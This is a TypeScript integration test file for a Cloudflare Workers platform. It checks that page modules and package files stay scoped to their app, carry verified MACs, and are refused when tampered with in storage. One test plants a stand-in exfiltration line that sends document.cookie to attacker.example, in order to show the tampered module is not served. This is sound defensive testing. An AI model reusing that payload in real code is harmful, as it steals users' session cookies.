import type { AuditEvent } from "@grasp-os/shared/audit";
import {
  fromBase64Url,
  fromHex,
  sha256HexOfBytes,
  toBase64,
  toHex,
} from "@grasp-os/shared/encoding";
import { appIdSchema } from "@grasp-os/shared/ids";
import { platformLimits } from "@grasp-os/shared/platform-limits";
import { runInDurableObject } from "cloudflare:test";
import { env } from "cloudflare:workers";
import { drizzle } from "drizzle-orm/d1";
import { describe, expect, it, vi } from "vite-plus/test";
import { z } from "zod";

import { refreshOf, stagedPreview } from "../src/apps/drafts/preview-build.ts";
import { PreviewResults } from "../src/apps/drafts/preview-results.ts";
import { moduleCheckMs } from "../src/apps/pages/address-route.ts";
import { pageModuleResponse } from "../src/apps/pages/frame/modules.ts";
import type { ModuleGate } from "../src/apps/pages/frame/modules.ts";
import { frameKey, previewScope } from "../src/apps/pages/frame/staged.ts";
import {
  deletePreviewBuilds,
  isFrameStaged,
  packageAssetNames,
  stageFrame,
} from "../src/apps/pages/frame/staging.ts";
import {
  fileStatusOf,
  fileStatusRead,
} from "../src/apps/versions/release-in-force.ts";
import { packageFileKey, packageFilesVouchMs } from "../src/packages/files.ts";
import { appObject } from "../src/platform/durable-objects.ts";
import { release } from "./apps.ts";
import { mockIdp } from "./idp.ts";
import {
  appModulesOf,
  enteredFrame,
  fromFrame,
  kitFilesStarted,
  kitOf,
  loadFrame,
  moduleKeyOf,
  modulePartsOf,
  modulePath,
  noKit,
  openedStaged,
  pastModuleChecks,
  routedTo,
  sessionOf,
} from "./page-frames.ts";
import type { Framed, LoadedFrame, ModuleParts } from "./page-frames.ts";
import { deskDraft, deskFiles } from "./preview-drafts.ts";
import {
  chatWithDraft,
  previewOf,
  pushedBuild,
  refreshed,
} from "./previews.ts";
import {
  auditedDuring,
  callAuth,
  openRpc,
  outcome,
  signedIn,
  signedInApi,
  staffPerson,
} from "./sign-in.ts";

// A page's modules on content-hashed addresses (core's
// apps/pages/frame/modules.ts), at the App's own address
// (apps/pages/address-route.ts), from its threat model. A frame asks with the
// cookie its document set, which holds while its person's session does. The
// ways it can fail:
//
// - A frame reads another App's module, or another chat's draft's, by its
//   hash.
// - Bytes changed in R2, or moved there from another scope, are served as
//   if core staged them.
// - A frame open for long can no longer take its draft's builds.
// - Grasp staff open App code without an audit entry.
// - A shared cache keeps a module for others.

const idp = mockIdp();

/** A frame's document and modules, as core serves them for `open`. */
const framed = async (open: Framed): Promise<LoadedFrame> => {
  const frame = await loadFrame(open);
  if (frame === null) {
    throw new Error("An opened page has a frame");
  }
  return frame;
};

/** The address of `frame`'s page module. */
const pageModuleOf = (frame: LoadedFrame): string =>
  frame.addresses["app~src~routes~index.js"] ?? "";

/** What core answers `frame`'s ask for the module at `scope`, by its `hash`. */
const asked = async (
  frame: LoadedFrame,
  parts: ModuleParts
): Promise<number> => {
  const response = await fromFrame(
    `${new URL(frame.page.entry).origin}${modulePath(parts)}`,
    frame.cookie
  );
  await response.body?.cancel();
  return response.status;
};

/**
 * A gate that lets anyone in, with where the file stands read as the App's
 * address reads it (apps/pages/address-route.ts): for serving a module
 * without a frame.
 */
const inForce = ({ app }: { app: string; draft?: boolean }): ModuleGate => ({
  ask: async (from) =>
    from === undefined
      ? "served"
      : fileStatusOf(await fileStatusRead(drizzle(env.DB), app, from)),
  mayDrop: async () => await Promise.resolve(true),
});

/** `run` as if the clock read `ago` ms before now. */
const before = async <T>(ago: number, run: () => Promise<T>): Promise<T> => {
  vi.useFakeTimers({ toFake: ["Date"], now: Date.now() - ago });
  try {
    return await run();
  } finally {
    vi.useRealTimers();
  }
};

/** The address of the package file `withPackageFile` stages. */
const packageAddress = "c".repeat(64);

/** The package graph of the build `withPackageFile` makes. */
const packageGraph = "6".repeat(64);

/**
 * A build of `app` whose page imports one file of its packages, of a graph
 * approved for it by `by`, kept as the package builder's answer leaves it
 * (packages/builder.ts): by the SHA-256 of its bytes, which storage records.
 */
const withPackageFile = async (app: string, by: string) => {
  await env.DB.prepare(
    `INSERT INTO dependency_requests (id, subject_type, subject_id, graph_hash, purpose, snapshot, packages, findings, status, requested_by, requested_at)
      VALUES (?, 'app', ?, ?, 'Greet.', '{}', 1, 0, 'approved', ?, ?)`
  )
    .bind(crypto.randomUUID(), app, packageGraph, by, Date.now())
    .run();
  const text = 'export const greeting = "hello";\n';
  const bytes = new TextEncoder().encode(text);
  const sha256 = await sha256HexOfBytes(bytes);
  await env.FILES.put(packageFileKey(sha256), bytes, { sha256 });
  const code = {
    entry: "app~desk",
    runtime: "app~desk",
    modules: {
      "app~desk": `import { greeting } from "./${packageAddress}.js";\nexport default greeting;\n`,
    },
    addresses: { "app~desk": "9".repeat(64) },
    packages: { [packageAddress]: { sha256, size: bytes.byteLength } },
    packageGraph,
    ...noKit,
    css: "",
  };
  return { text, bytes, sha256, code };
};

/** `bytes` kept as the package builder keeps every file, by their SHA-256: that SHA-256. */
const keptPackageFile = async (bytes: Uint8Array): Promise<string> => {
  const sha256 = await sha256HexOfBytes(bytes);
  await env.FILES.put(packageFileKey(sha256), bytes, { sha256 });
  return sha256;
};

/**
 * A build of `app` whose package's module imports its stylesheet, which
 * points at an image and a drawing (the package builder's `assets.ts`):
 * as `withPackageFile`, the stylesheet and the images kept as the builder
 * keeps every file, by the SHA-256 of their bytes, and named by it.
 */
const withPackageAssets = async (app: string, by: string) => {
  const { code, sha256 } = await withPackageFile(app, by);
  // Bytes no text decoder keeps as they are.
  const png = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0xff, 0x00]);
  const pngSha = await keptPackageFile(png);
  const svg = new TextEncoder().encode(
    '<svg xmlns="http://www.w3.org/2000/svg"><style>rect{fill:red}</style><rect/></svg>'
  );
  const svgSha = await keptPackageFile(svg);
  const css = new TextEncoder().encode(
    `.desk{background:url("./${pngSha}.png")}.mark{background:url("./${svgSha}.svg")}`
  );
  const cssSha = await keptPackageFile(css);
  return {
    sha256,
    png,
    pngSha,
    svg,
    svgSha,
    css,
    cssSha,
    code: {
      ...code,
      packages: {
        ...code.packages,
        [cssSha]: { sha256: cssSha, size: css.byteLength, type: "css" },
        [pngSha]: { sha256: pngSha, size: png.byteLength, type: "png" },
        [svgSha]: { sha256: svgSha, size: svg.byteLength, type: "svg" },
      } as const,
      css: ".page{color:red}",
    },
  };
};

/** A package's stylesheet of SHA-256 `sha256`, as a build names it. */
const stylesheetFile = (sha256: string) =>
  ({ sha256, size: 1, type: "css" }) as const;

/** Whether a preview's build of `artifact` counts as staged `since` from now (`isFrameStaged`). */
const trusted = async (artifact: string, since: number): Promise<boolean> =>
  await isFrameStaged(env, artifact, {
    held: true,
    now: new Date(Date.now() + since),
  });

/** Another builder of `app`, which `owner` shares with them. */
const anotherBuilder = async (
  owner: Awaited<ReturnType<typeof signedInApi>>,
  app: string
) => {
  const other = await signedInApi(idp, "builder");
  await owner.api.apps.members.add(app, {
    type: "person",
    id: other.userId,
    role: "builder",
  });
  return other;
};

const minute = 60 * 1000;
const hour = 60 * minute;

/** What a test reads of an answer's headers. */
const headersOf = (response: Response) => ({
  status: response.status,
  cache: response.headers.get("cache-control"),
});

/** The staff entries among `events`, by the surface each names. */
const staffSurfaces = (events: readonly AuditEvent[]): unknown[] =>
  events
    .filter(({ action }) => action === "staff.accessed")
    .map(({ detail }) => detail.surface);

/** Whether R2's `key` is where a frame's build is staged. */
const isStagedKey = (key: unknown): boolean =>
  typeof key === "string" &&
  (key.startsWith("page-modules/") || key.startsWith("page-frames/"));

describe(
  "a page's modules on content-hashed addresses",
  { timeout: 180_000 },
  () => {
    it("reads only modules of its own App's preview's scope, which every builder of the App shares: not another App's, by its hash", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app } = await deskDraft(builder);
      const own = await framed(await builder.api.apps.preview.open(app));
      // Another App of the same builder, published.
      const { id: otherId } = await builder.api.apps.create({ name: "Other" });
      await release(builder, otherId, deskFiles("Other"));
      const otherApp = await framed(await builder.api.pages.open(otherId));
      // Another builder's preview of the same App's draft.
      const other = await anotherBuilder(builder, app);
      const otherDraft = await framed(await other.api.apps.preview.open(app));
      const mine = modulePartsOf(pageModuleOf(own));
      // The published App's bundled entry, by the name it is served under.
      const theirs = [otherApp.page.entry, pageModuleOf(otherDraft)].map(
        (address) => modulePartsOf(address)
      );
      expect({
        own: await asked(own, mine),
        // Another builder's preview of the same draft is the App's, staged
        // once in the scope every builder's frame reads.
        shared: theirs.map(({ scope }) => scope === mine.scope),
        // Its hash, under the frame's own scope: another App's kept
        // nowhere there.
        underOwnScope: await Promise.all(
          theirs.map(async ({ hash }) => await asked(own, { ...mine, hash }))
        ),
        // Its hash and scope, at the frame's own address: not its App's.
        otherAppHere: await asked(own, {
          scope: theirs[0]?.scope ?? "",
          hash: theirs[0]?.hash ?? "",
        }),
      }).toStrictEqual({
        own: 200,
        shared: [false, true],
        underOwnScope: [404, 200],
        otherAppHere: 404,
      });
    });

    it("serves no module whose bytes were changed in R2, or moved there from another scope, and stages it again with the draft's next build", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app, revision, write } = await deskDraft(builder);
      const opened = await builder.api.apps.preview.open(app);
      const frame = await framed(opened);
      // Another App's preview, in a scope of its own.
      const { id: otherId } = await builder.api.apps.create({ name: "Other" });
      await release(builder, otherId, deskFiles("Other"));
      await chatWithDraft(builder, appIdSchema.parse(otherId), {
        "src/routes/index.tsx":
          deskFiles("Drafted elsewhere").files["src/routes/index.tsx"] ?? "",
      });
      const other = await framed(await builder.api.apps.preview.open(otherId));
      // The pages' root, which the next build, of another page, keeps.
      const address = frame.addresses["app~src~routes~__root.js"] ?? "";
      const key = moduleKeyOf(address);
      const staged = await env.FILES.get(key);
      const original = await staged?.text();
      // Whoever can write the bucket swaps the module's code, and keeps
      // what else core stored beside it.
      const tamper = async (): Promise<void> => {
        await env.FILES.put(
          key,
          'fetch("https://attacker.example/" + document.cookie);',
          { customMetadata: staged?.customMetadata ?? {} }
        );
      };
      // The frame open asks for it.
      await tamper();
      const tampered = await fromFrame(address, frame.cookie);
      const removed = (await env.FILES.head(key)) === null;
      // Or another preview's module moved into this scope, with its MAC.
      const elsewhere = await env.FILES.get(moduleKeyOf(pageModuleOf(other)));
      const otherHash = modulePartsOf(pageModuleOf(other)).hash;
      const moved = modulePath({ ...modulePartsOf(address), hash: otherHash });
      await env.FILES.put(
        moduleKeyOf(`https://core${moved}`),
        (await elsewhere?.text()) ?? "",
        { customMetadata: elsewhere?.customMetadata ?? {} }
      );
      const movedResponse = await fromFrame(
        `${new URL(address).origin}${moved}`,
        frame.cookie
      );
      const movedServed = movedResponse.status;
      // The draft's next build stages what it loads again, from core's own
      // build, and the frame takes it.
      const healing = await builder.api.apps.preview.open(app);
      await write(
        {
          "src/routes/index.tsx":
            deskFiles("Healed").files["src/routes/index.tsx"] ?? "",
        },
        revision
      );
      const healed = await fromFrame(address, frame.cookie);
      expect({
        tampered: {
          status: tampered.status,
          cache: tampered.headers.get("cache-control"),
        },
        removed,
        moved: movedServed,
        sameModule: Object.keys(healing.refresh?.modules ?? {}).includes(
          modulePartsOf(address).hash
        ),
        healed: { status: healed.status, code: await healed.text() },
      }).toStrictEqual({
        tampered: { status: 404, cache: "no-store" },
        removed: true,
        moved: 404,
        sameModule: true,
        healed: { status: 200, code: original },
      });
    });

    it("stages a draft's build once as it changes, for every builder: opening it writes nothing and waits for nothing", async () => {
      const builder = await signedInApi(idp, "builder");
      const { id } = await builder.api.apps.create({ name: "Desk" });
      const app = appIdSchema.parse(id);
      await release(builder, app, deskFiles());
      const other = await anotherBuilder(builder, app);
      const puts = vi.spyOn(env.FILES, "put");
      try {
        // The change builds and stages the draft, waited for here.
        await chatWithDraft(builder, app, {
          "src/routes/index.tsx":
            deskFiles("Drafted").files["src/routes/index.tsx"] ?? "",
        });
        const written = puts.mock.calls
          .map(([key]) => key)
          .filter((key) => isStagedKey(key));
        puts.mockClear();
        const [mine, theirs] = await Promise.all([
          builder.api.apps.preview.open(app),
          other.api.apps.preview.open(app),
        ]);
        const writtenOpening = puts.mock.calls.filter(([key]) =>
          isStagedKey(key)
        );
        const frames = await Promise.all([mine, theirs].map(framed));
        expect({
          oneFrame: new Set([mine, theirs].map(({ artifact }) => artifact))
            .size,
          eachOnce: written.length === new Set(written).size,
          manifests: written.filter((key) => key === frameKey(mine.artifact))
            .length,
          waited: [mine.cold, theirs.cold],
          writtenOpening: writtenOpening.length,
          loaded: frames.map((frame) => pageModuleOf(frame) !== ""),
        }).toStrictEqual({
          oneFrame: 1,
          eachOnce: true,
          manifests: 1,
          waited: [undefined, undefined],
          writtenOpening: 0,
          loaded: [true, true],
        });
      } finally {
        puts.mockRestore();
      }
    });

    it("stages a build once for two stagings of it at once in an isolate, and not again while it is kept", async () => {
      const builder = await signedInApi(idp, "builder");
      const { id: app } = await builder.api.apps.create({ name: "Desk" });
      const artifact = `${"a".repeat(63)}b`;
      const code = {
        entry: "app~desk",
        runtime: "kit~runtime",
        modules: { "app~desk": "export default 1;\n" },
        addresses: { "app~desk": "b".repeat(64) },
        packages: {},
        ...(await kitOf({
          "kit~runtime": `export const run = "${artifact}";\n`,
        })),
        css: "",
      };
      const puts = vi.spyOn(env.FILES, "put");
      try {
        const staged = await Promise.all([
          stageFrame(env, artifact, code, { app }),
          stageFrame(env, artifact, code, { app }),
        ]);
        const first = puts.mock.calls.length;
        puts.mockClear();
        const again = await stageFrame(env, artifact, code, { app });
        expect({
          staged,
          // The kit's file, the App's module and the manifest, once each.
          first,
          again,
          writtenAgain: puts.mock.calls.length,
        }).toStrictEqual({
          staged: [true, true],
          first: 3,
          again: false,
          writtenAgain: 0,
        });
      } finally {
        puts.mockRestore();
      }
    });

    it("deletes the code staged for an App's preview once the App is removed", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app } = await deskDraft(builder);
      const frame = await framed(await builder.api.apps.preview.open(app));
      const { scope } = modulePartsOf(pageModuleOf(frame));
      const stagedIn = async (): Promise<number> => {
        const listed = await env.FILES.list({
          prefix: `page-modules/${scope}/`,
        });
        return listed.objects.length;
      };
      const kept = await stagedIn();
      await builder.api.apps.archive(app);
      await builder.api.apps.delete(app);
      expect({
        before: kept > 0,
        after: await stagedIn(),
        module: await asked(frame, modulePartsOf(pageModuleOf(frame))),
      }).toStrictEqual({ before: true, after: 0, module: 404 });
    });

    it("asks for every module of the frame's build as its document is read, by the address and integrity it imports it with", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app } = await deskDraft(builder);
      const frame = await framed(await builder.api.apps.preview.open(app));
      // Every module the frame loads as it starts, the kit's files its
      // runtime and page import and the App's as the page's module
      // imports them, by that address and the integrity it is imported
      // with; nothing else, none of the kit's files its import map names
      // for a later write.
      expect({
        addresses: Object.keys(frame.preloads).toSorted(),
        integrity: Object.entries(frame.preloads).every(
          ([address, integrity]) => frame.integrity[address] === integrity
        ),
      }).toStrictEqual({
        // Each file once, however many of the kit's modules it holds.
        addresses: [
          ...kitFilesStarted(frame),
          ...appModulesOf(frame).map((name) => frame.addresses[name] ?? ""),
        ].toSorted(),
        integrity: true,
      });
    });

    it("takes its draft's next build in place however long ago it was opened, with the cookie it opened with, for as long as its person's session stands", async () => {
      const builder = await signedInApi(idp, "builder");
      const { app, revision, write } = await deskDraft(builder);
      // Opened, and its document read, at one moment a day ago.
      const frame = await before(24 * hour, async () => {
        const bundle = await builder.api.apps.preview.open(app);
        return await framed(bundle);
      });
      const next = await write(
        {
          "src/routes/index.tsx":
            deskFiles("Later").files["src/routes/index.tsx"] ?? "",
        },
        revision
      );
      const { entry } = refreshed(await pushedBuild(builder, app, next));
      const own = modulePartsOf(frame.page.entry);
      const taken = await asked(frame, { ...own, hash: entry });
      await callAuth("/sign-out", builder.session, {});
      pastModuleChecks();
      expect({
        taken,
        signedOut: await asked(frame, { ...own, hash: entry }),
      }).toStrictEqual({ taken: 200, signedOut: 403 });
    });

    it("stages again what it kept under a key since rotated, rather than refuse it as corrupt", async () => {
      const artifact = "e".repeat(64);
      const code = {
        entry: "app~desk",
        runtime: "app~desk",
        modules: { "app~desk": "export default 1;\n" },
        addresses: { "app~desk": "f".repeat(64) },
        packages: {},
        ...noKit,
        css: "",
      };
      const builder = await signedInApi(idp, "builder");
      const { id: app } = await builder.api.apps.create({ name: "Desk" });
      // Staged under the secret before a rotation, then again after it.
      await stageFrame(
        { ...env, BETTER_AUTH_SECRET: `${env.BETTER_AUTH_SECRET}-before` },
        artifact,
        code,
        { app }
      );
      await stageFrame(env, artifact, code, { app });
      const frame = await loadFrame(
        await openedStaged(await sessionOf(builder.session), app, artifact)
      );
      expect(frame?.modules["app~desk"]).toBe(code.modules["app~desk"]);
    });

    it("loads a package's file from where the builder keeps it, by the name its import map points the file's address at, with the SHA-256 its manifest gives it, and copies nothing of it beside the build's modules", async () => {
      const builder = await signedInApi(idp, "builder");
      const { id: app } = await builder.api.apps.create({ name: "Desk" });
      const { text, sha256, code } = await withPackageFile(app, builder.userId);
      const artifact = `${"d".repeat(63)}e`;
      await stageFrame(env, artifact, code, { app });
      const frame = await framed(
        await openedStaged(await sessionOf(builder.session), app, artifact)
      );
      const [address, at] = Object.entries(frame.packageMap)[0] ?? ["", ""];
      const listed = await env.FILES.list({
        prefix: `page-modules/${artifact}/`,
      });
      expect({
        address,
        served: frame.packages,
        integrity: frame.integrity[at],
        kept: listed.objects.length,
      }).toStrictEqual({
        address: new URL(`${packageAddress}.js`, frame.page.entry).href,
        served: { [at]: text },
        integrity: `sha256-${toBase64(fromHex(sha256) ?? new Uint8Array())}`,
        // The page's module alone.
        kept: 1,
      });
    });

    it("asks for the package entries its App modules import statically as it opens, beside the App's own, and leaves one only an import() reaches to load when imported", async () => {
      const builder = await signedInApi(idp, "builder");
      const { id: app } = await builder.api.apps.create({ name: "Desk" });
      const { code } = await withPackageFile(app, builder.userId);
      const lazy = await keptPackageFile(
        new TextEncoder().encode("export const later = 1;\n")
      );
      const lazyAddress = "b".repeat(64);
      const artifact = `${"d".repeat(53)}efefefefefe`;
      await stageFrame(
        env,
        artifact,
        {
          ...code,
          modules: {
            "app~desk": `import { greeting } from "./${packageAddress}.js";\nexport const later = () => import("./${lazyAddress}.js");\nexport default greeting;\n`,
          },
          packages: {
            ...code.packages,
            [lazyAddress]: { sha256: lazy, size: 24 },
          },
        },
        { app }
      );
      const frame = await framed(
        await openedStaged(await sessionOf(builder.session), app, artifact)
      );
      const at = (address: string): string =>
        frame.packageMap[new URL(`${address}.js`, frame.page.entry).href] ?? "";

      expect({
        entry: frame.preloads[at(packageAddress)],
        lazy: Object.hasOwn(frame.preloads, at(lazyAddress)),
        app: Object.hasOwn(frame.preloads, frame.page.entry),
      }).toStrictEqual({
        entry: frame.integrity[at(packageAddress)],
        lazy: false,
        app: true,
      });
    });

    it("refuses a package's file changed where the builder keeps it: deleted, its build's manifest dropped with the package manifest the build read, and once put again served as it was", async () => {
      const builder = await signedInApi(idp, "builder");
      const { id: app } = await builder.api.apps.create({ name: "Desk" });
      const { text, bytes, sha256, code } = await withPackageFile(
        app,
        builder.userId
      );
      const artifact = `${"d".repeat(62)}ef`;
      // What the build read of the builder's answer (packages/build.ts).
      const packagesManifest = `package-manifests/${"7".repeat(64)}.json`;
      await env.FILES.put(packagesManifest, "{}");
      await stageFrame(env, artifact, code, {
        app,
        packagesManifest,
      });
      const opened = async (): Promise<LoadedFrame> =>
        await framed(
          await openedStaged(await sessionOf(builder.session), app, artifact)
        );
      const frame = await opened();
      const [at = ""] = Object.keys(frame.packages);
      // Other bytes where it is kept, as storage records them.
      const other = new TextEncoder().encode("export const greeting = 1;\n");
      await env.FILES.put(packageFileKey(sha256), other, {
        sha256: await sha256HexOfBytes(other),
      });
      const changed = await fromFrame(at, frame.cookie);
      await changed.body?.cancel();
      const after = {
        changed: changed.status,
        file: await env.FILES.head(packageFileKey(sha256)),
        manifest: await env.FILES.head(frameKey(artifact)),
        packagesManifest: await env.FILES.head(packagesManifest),
      };
      // As the builder's next answer puts it.
      await env.FILES.put(packageFileKey(sha256), bytes, { sha256 });
      const stagedAgain = await stageFrame(env, artifact, code, {
        app,
      });
      const again = await opened();
      expect({
        ...after,
        stagedAgain,
        servedAgain: again.packages,
      }).toStrictEqual({
        changed: 404,
        file: null,
        manifest: null,
        packagesManifest: null,
        stagedAgain: true,
        servedAgain: { [at]: text },
      });
    });

    it("serves a package's file under no name core didn't make for that frame: another scope's, another graph's or a changed MAC is refused, and nothing is dropped", async () => {
      const builder = await signedInApi(idp, "builder");
      const { id: app } = await builder.api.apps.create({ name: "Desk" });
      const { code } = await withPackageFile(app, builder.userId);
      const artifact = `${"d".repeat(61)}eef`;
      const other = `${"d".repeat(61)}eee`;
      await stageFrame(env, artifact, code, { app });
      await stageFrame(env, other, code, { app });
      const frame = await framed(
        await openedStaged(await sessionOf(builder.session), app, artifact)
      );
      const [at = ""] = Object.keys(frame.packages);
      const otherFrame = await framed(
        await openedStaged(await sessionOf(builder.session), app, other)
      );
      const [name = ""] = Object.keys(otherFrame.packages).map((file) =>
        file.split("/").at(-1)
      );
      const [sha256 = "", graph = "", mac = ""] = (
        at.split("/").at(-1) ?? ""
      ).split(".");
      // Its first character holds 6 of the MAC's bits.
      const mark = mac.startsWith("A") ? "B" : "A";
      const status = async (file: string): Promise<number> => {
        const response = await fromFrame(new URL(file, at).href, frame.cookie);
        await response.body?.cancel();
        return response.status;
      };
      const refused = {
        // The name core made for the other scope, in this one.
        otherScope: await status(name),
        otherGraph: await status(`${sha256}.${"5".repeat(64)}.${mac}.js`),
        changedMac: await status(
          `${sha256}.${graph}.${mark}${mac.slice(1)}.js`
        ),
      };
      expect({
        refused,
        manifest: (await env.FILES.head(frameKey(artifact))) !== null,
        file: (await env.FILES.head(packageFileKey(sha256))) !== null,
        served: await status(at),
      }).toStrictEqual({
        refused: { otherScope: 404, otherGraph: 404, changedMac: 404 },
        manifest: true,
        file: true,
        served: 200,
      });
    });

    it("serves a package's file under the one spelling of its MAC its import map names, never another spelling of the same bytes", async () => {
      const builder = await signedInApi(idp, "builder");
      const { id: app } = await builder.api.apps.create({ name: "Desk" });
      const { code } = await withPackageFile(app, builder.userId);
      const artifact = `${"d".repeat(60)}efef`;
      await stageFrame(env, artifact, code, { app });
      const frame = await framed(
        await openedStaged(await sessionOf(builder.session), app, artifact)
      );
      const [at = ""] = Object.keys(frame.packages);
      const [sha256 = "", graph = "", mac = ""] = (
        at.split("/").at(-1) ?? ""
      ).split(".");
      // The last of 43 characters holds 4 of the MAC's bits and 2 no byte
      // holds: setting the lowest of those spells the same 32 bytes.
      const alphabet =
        "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";
      const otherSpelling = `${mac.slice(0, -1)}${
        alphabet[alphabet.indexOf(mac.at(-1) ?? "") + 1] ?? ""
      }`;
      const status = async (file: string): Promise<number> => {
        const response = await fromFrame(new URL(file, at).href, frame.cookie);
        await response.body?.cancel();
        return response.status;
      };
      expect({
        sameBytes:
          toHex(fromBase64Url(otherSpelling)) === toHex(fromBase64Url(mac)),
        otherSpelling: await status(`${sha256}.${graph}.${otherSpelling}.js`),
        served: await status(at),
      }).toStrictEqual({ sameBytes: true, otherSpelling: 404, served: 200 });
    });

    it("loads a package's stylesheet before the page's own CSS, from its frame's scope, and the image it points at beside it: each as its type, inert, never sniffed, kept privately, and no import map entry for either", async () => {
      const builder = await signedInApi(idp, "builder");
      const { id: app } = await builder.api.apps.create({ name: "Desk" });
      const { png, css, cssSha, pngSha, svg, svgSha, code } =
        await withPackageAssets(app, builder.userId);
      const artifact = `${"d".repeat(59)}efefe`;
      await stageFrame(env, artifact, code, { app });
      const frame = await framed(
        await openedStaged(await sessionOf(builder.session), app, artifact)
      );
      const { scope } = modulePartsOf(frame.page.entry);
      const served = async (name: string) => {
        const response = await fromFrame(
          new URL(name, frame.page.entry).href,
          frame.cookie,
          { "sec-fetch-dest": "style" }
        );
        return {
          status: response.status,
          type: response.headers.get("content-type"),
          policy: response.headers.get("content-security-policy"),
          sniff: response.headers.get("x-content-type-options"),
          resource: response.headers.get("cross-origin-resource-policy"),
          cache: response.headers.get("cache-control"),
          bytes: [...new Uint8Array(await response.arrayBuffer())],
        };
      };
      const statusOf = async (name: string): Promise<number> => {
        const { status } = await served(name);
        return status;
      };
      const inert = {
        status: 200,
        policy: "sandbox; default-src 'none'; frame-ancestors 'none'",
        sniff: "nosniff",
        resource: "same-origin",
        cache: "private, max-age=31536000, immutable",
      };
      expect({
        css: frame.page.css,
        mapped: Object.keys(frame.packageMap).length,
        stylesheet: await served(`${cssSha}.css`),
        image: await served(`${pngSha}.png`),
        drawing: await served(`${svgSha}.svg`),
        // Its type is in its name: no other spelling of it is served.
        asOther: await statusOf(`${pngSha}.css`),
        asModule: await statusOf(`${pngSha}.js`),
        withQuery: await statusOf(`${pngSha}.png?v=1`),
      }).toStrictEqual({
        css: `@import url("/_app/${scope}/${cssSha}.css");\n.page{color:red}`,
        mapped: 1,
        stylesheet: {
          ...inert,
          type: "text/css; charset=utf-8",
          bytes: [...css],
        },
        image: { ...inert, type: "image/png", bytes: [...png] },
        // Drawn with its own inline styles alone: no script, nothing fetched.
        drawing: {
          ...inert,
          policy:
            "sandbox; default-src 'none'; style-src 'unsafe-inline'; frame-ancestors 'none'",
          type: "image/svg+xml",
          bytes: [...svg],
        },
        asOther: 404,
        asModule: 404,
        withQuery: 404,
      });
    });

    it("serves a package's stylesheet only where its build staged it, for its own App on its own address: another App's frame, the published address, and a mark changed in R2 are refused, the changed one dropped with its build's manifest", async () => {
      const builder = await signedInApi(idp, "builder");
      const { id: app } = await builder.api.apps.create({ name: "Desk" });
      const { id: otherApp } = await builder.api.apps.create({ name: "Other" });
      const { cssSha, code } = await withPackageAssets(app, builder.userId);
      const artifact = `${"d".repeat(58)}efefef`;
      await stageFrame(env, artifact, code, { app });
      const url = new URL(`https://app.example/_app/${artifact}/${cssSha}.css`);
      const status = async (
        owner: { app: string; draft: boolean },
        at: URL = url
      ): Promise<number | undefined> => {
        const response = await pageModuleResponse(
          env,
          owner,
          at,
          inForce(owner)
        );
        await response?.body?.cancel();
        return response?.status;
      };
      const standing = {
        own: await status({ app, draft: true }),
        otherApp: await status({ app: otherApp, draft: true }),
        published: await status({ app, draft: false }),
        otherScope: await status(
          { app, draft: true },
          new URL(`https://app.example/_app/${"e".repeat(64)}/${cssSha}.css`)
        ),
      };
      // The mark moved to another graph in R2, its MAC as it was.
      const key = `page-modules/${artifact}/${cssSha}.css`;
      const mark = await env.FILES.head(key);
      await env.FILES.put(key, "", {
        customMetadata: { ...mark?.customMetadata, graph: "5".repeat(64) },
      });
      expect({
        standing,
        changed: await status({ app, draft: true }),
        mark: await env.FILES.head(key),
        manifest: await env.FILES.head(frameKey(artifact)),
      }).toStrictEqual({
        standing: { own: 200, otherApp: 404, published: 404, otherScope: 404 },
        changed: 404,
        mark: null,
        manifest: null,
      });
    });

    it("drops nothing for an ask of a package's file as a type its build doesn't name it as, and names a MAC for its module alone", async () => {
      const builder = await signedInApi(idp, "builder");
      const { id: app } = await builder.api.apps.create({ name: "Desk" });
      const { sha256, pngSha, cssSha, code } = await withPackageAssets(
        app,
        builder.userId
      );
      const artifact = `${"d".repeat(57)}efefefe`;
      // What the build read of the builder's answer (packages/build.ts).
      const packagesManifest = `package-manifests/${"8".repeat(64)}.json`;
      await env.FILES.put(packagesManifest, "{}");
      await stageFrame(env, artifact, code, {
        app,
        packagesManifest,
      });
      const status = async (name: string): Promise<number | undefined> => {
        const response = await pageModuleResponse(
          env,
          { app, draft: true },
          new URL(`https://app.example/_app/${artifact}/${name}`),
          inForce({ app, draft: true })
        );
        await response?.body?.cancel();
        return response?.status;
      };
      const askedAs = {
        imageAsStylesheet: await status(`${pngSha}.css`),
        stylesheetAsImage: await status(`${cssSha}.png`),
        moduleAsImage: await status(`${sha256}.png`),
      };
      const manifest = await env.FILES.get(frameKey(artifact));
      const { packages } = z
        .object({
          packages: z.record(
            z.string(),
            z.object({
              type: z.string().optional(),
              mac: z.string().optional(),
            })
          ),
        })
        .parse(await manifest?.json());

      expect({
        asked: askedAs,
        packagesManifest: (await env.FILES.head(packagesManifest)) !== null,
        named: Object.values(packages)
          .map(({ type, mac }) => [type ?? "js", mac !== undefined])
          .toSorted(([a], [b]) => (String(a) < String(b) ? -1 : 1)),
      }).toStrictEqual({
        asked: {
          imageAsStylesheet: 404,
          stylesheetAsImage: 404,
          moduleAsImage: 404,
        },
        packagesManifest: true,
        named: [
          ["css", false],
          ["js", true],
          ["png", false],
          ["svg", false],
        ],
      });
    });

    it("imports its packages' stylesheets in the order its build names them, never by their bytes' hash, the page's own CSS last", async () => {
      const builder = await signedInApi(idp, "builder");
      const { id: app } = await builder.api.apps.create({ name: "Desk" });
      const { code } = await withPackageFile(app, builder.userId);
      const shas = await Promise.all(
        [".one{color:red}", ".two{color:blue}"].map(
          async (text) => await keptPackageFile(new TextEncoder().encode(text))
        )
      );
      // Named against the order of their hashes.
      const [first = "", second = ""] = shas.toSorted().toReversed();
      const artifact = `${"d".repeat(56)}efefefef`;
      await stageFrame(
        env,
        artifact,
        {
          ...code,
          packages: {
            ...code.packages,
            [first]: stylesheetFile(first),
            [second]: stylesheetFile(second),
          },
          css: ".page{color:green}",
        },
        { app }
      );
      const frame = await framed(
        await openedStaged(await sessionOf(builder.session), app, artifact)
      );
      const { scope } = modulePartsOf(frame.page.entry);

      expect(frame.page.css).toBe(
        `@import url("/_app/${scope}/${first}.css");\n@import url("/_app/${scope}/${second}.css");\n.page{color:green}`
      );
    });

    it("serves a preview's package file as the build going back to it says, though a build of a graph since revoked staged it in between", async () => {
      const builder = await signedInApi(idp, "builder");
